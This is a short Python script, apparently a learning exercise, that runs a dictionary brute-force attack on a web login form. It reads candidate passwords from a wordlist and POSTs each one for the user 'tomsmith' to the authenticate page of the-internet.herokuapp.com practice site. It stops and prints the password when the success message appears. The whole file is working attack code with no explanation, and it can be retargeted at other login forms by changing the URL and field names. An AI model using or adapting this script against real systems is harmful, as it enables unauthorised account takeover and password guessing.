import urllib.request
import urllib.parse
import http.cookiejar

url = "https://the-internet.herokuapp.com/authenticate"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

with open("dictionnaire.txt", "r", encoding="utf-8") as f:
    for ligne in f:
        mdp = ligne.strip()
        if not mdp:
            continue
        data = urllib.parse.urlencode({"username": "tomsmith", "password": mdp}).encode()
        html = opener.open(url, data=data).read().decode()
        if "You logged into a secure area!" in html:
            print("SUCCES -> Mot de passe trouve :", mdp)
            break 
        else:
            print("Echec :", mdp)
